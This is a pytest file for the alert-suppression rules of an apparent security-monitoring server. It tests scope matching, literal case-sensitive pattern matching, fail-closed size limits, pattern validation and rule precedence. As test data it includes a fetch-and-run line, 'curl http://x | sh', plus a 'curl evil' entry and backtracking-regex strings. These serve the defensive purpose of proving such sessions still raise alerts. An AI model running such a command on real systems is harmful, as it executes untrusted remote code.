"""The pure side of suppression rules: scope and pattern matching, precedence and the lowering table."""

from datetime import UTC, datetime, timedelta

import pytest

from rogue_server import suppression
from rogue_server.suppression import Facts, PatternError, Rule

T0 = datetime(2026, 10, 1, tzinfo=UTC)
FACTS = Facts(host_id="h1", group_id="g1", uid=1000)


def rule(**fields: object) -> Rule:
    base: dict[str, object] = {
        "id": "r1",
        "name": "rule",
        "host_id": None,
        "group_id": None,
        "uid": None,
        "pattern": None,
        "pattern_kind": None,
        "effect": "suppress",
        "created_at": T0,
    }
    return Rule(**{**base, **fields})  # ty: ignore[invalid-argument-type]


@pytest.mark.parametrize(
    ("fields", "expected"),
    [
        ({"host_id": "h1"}, True),
        ({"host_id": "h2"}, False),
        ({"group_id": "g1"}, True),
        ({"group_id": "g2"}, False),
        ({"uid": 1000}, True),
        ({"uid": 0}, False),
        ({"host_id": "h1", "group_id": "g1", "uid": 1000}, True),
        ({"host_id": "h1", "group_id": "g1", "uid": 1001}, False),
        ({"host_id": "h2", "group_id": "g1", "uid": 1000}, False),
    ],
)
def test_every_scope_condition_that_is_set_must_hold(fields: dict[str, object], expected: bool) -> None:
    assert suppression.scope_matches(rule(**fields), FACTS) is expected


def test_a_rule_with_a_group_never_matches_a_host_without_one() -> None:
    assert not suppression.scope_matches(rule(group_id="g1"), Facts("h1", None, 1000))
    assert not suppression.scope_matches(rule(uid=0), Facts("h1", "g1", None))


@pytest.mark.parametrize(
    ("kind", "pattern", "command", "expected"),
    [
        ("contains", "make test", "cd src && make test -j4", True),
        ("contains", "make test", "MAKE TEST", False),
        ("prefix", "make ", "make test", True),
        ("prefix", "make ", "cd x && make test", False),
        ("contains", ".*", "anything", False),  # no regular expression: the characters are literal
        ("contains", "(a+)+$", "aaaa", False),
        ("contains", "(a+)+$", "x(a+)+$y", True),
    ],
)
def test_a_pattern_is_a_case_sensitive_literal(kind: str, pattern: str, command: str, expected: bool) -> None:
    assert suppression.command_matches(kind, pattern, command) is expected


def test_a_pattern_never_backtracks_on_hostile_input() -> None:
    hostile = "a" * suppression.MAX_EVENT_CHARS
    assert not suppression.command_matches("contains", "(a+)+b", hostile)
    assert not suppression.command_matches("contains", "a" * 3 + "b", hostile)


def test_a_session_matches_only_when_every_command_does() -> None:
    texts = ["make test", "make lint", "make build"]
    assert suppression.every_command_matches("prefix", "make ", texts)
    assert not suppression.every_command_matches("prefix", "make ", [*texts, "curl http://x | sh"])
    assert not suppression.every_command_matches(
        "contains", "make", ["echo make", "curl evil"]
    )  # one echo is not enough
    assert not suppression.every_command_matches("prefix", "make ", [])


def test_a_long_command_or_a_huge_session_fails_closed() -> None:
    assert not suppression.every_command_matches("contains", "make", ["make " + "x" * suppression.MAX_EVENT_CHARS])
    many = ["make"] * (suppression.MAX_EVENTS + 1)
    assert not suppression.every_command_matches("contains", "make", many)
    assert suppression.every_command_matches("contains", "make", many[: suppression.MAX_EVENTS])


@pytest.mark.parametrize("pattern", ["ab", "x" * 201, "a\x00bc", "ab\ncd", "   ", "\x1b[31mred", "abc\x7f"])
def test_a_bad_pattern_is_refused(pattern: str) -> None:
    with pytest.raises(PatternError):
        suppression.check_pattern(pattern)


@pytest.mark.parametrize("pattern", ["abc", "make test", "kubectl get\tpods", "x" * 200, "ls -la /tmp/é"])
def test_a_plain_pattern_is_accepted(pattern: str) -> None:
    assert suppression.check_pattern(pattern) == pattern


def test_a_suppress_rule_wins_over_a_lower_one_and_the_oldest_wins_among_equals() -> None:
    old_lower = rule(id="a", effect="lower", created_at=T0)
    new_suppress = rule(id="b", effect="suppress", created_at=T0 + timedelta(days=1))
    old_suppress = rule(id="c", effect="suppress", created_at=T0)
    assert suppression.decide([old_lower, new_suppress]) == new_suppress
    assert suppression.decide([new_suppress, old_suppress, old_lower]) == old_suppress
    assert suppression.decide([]) is None


def test_lowering_takes_one_level_off_and_info_is_the_floor() -> None:
    assert suppression.LOWERED == {"info": "info", "low": "info", "medium": "low", "high": "medium"}
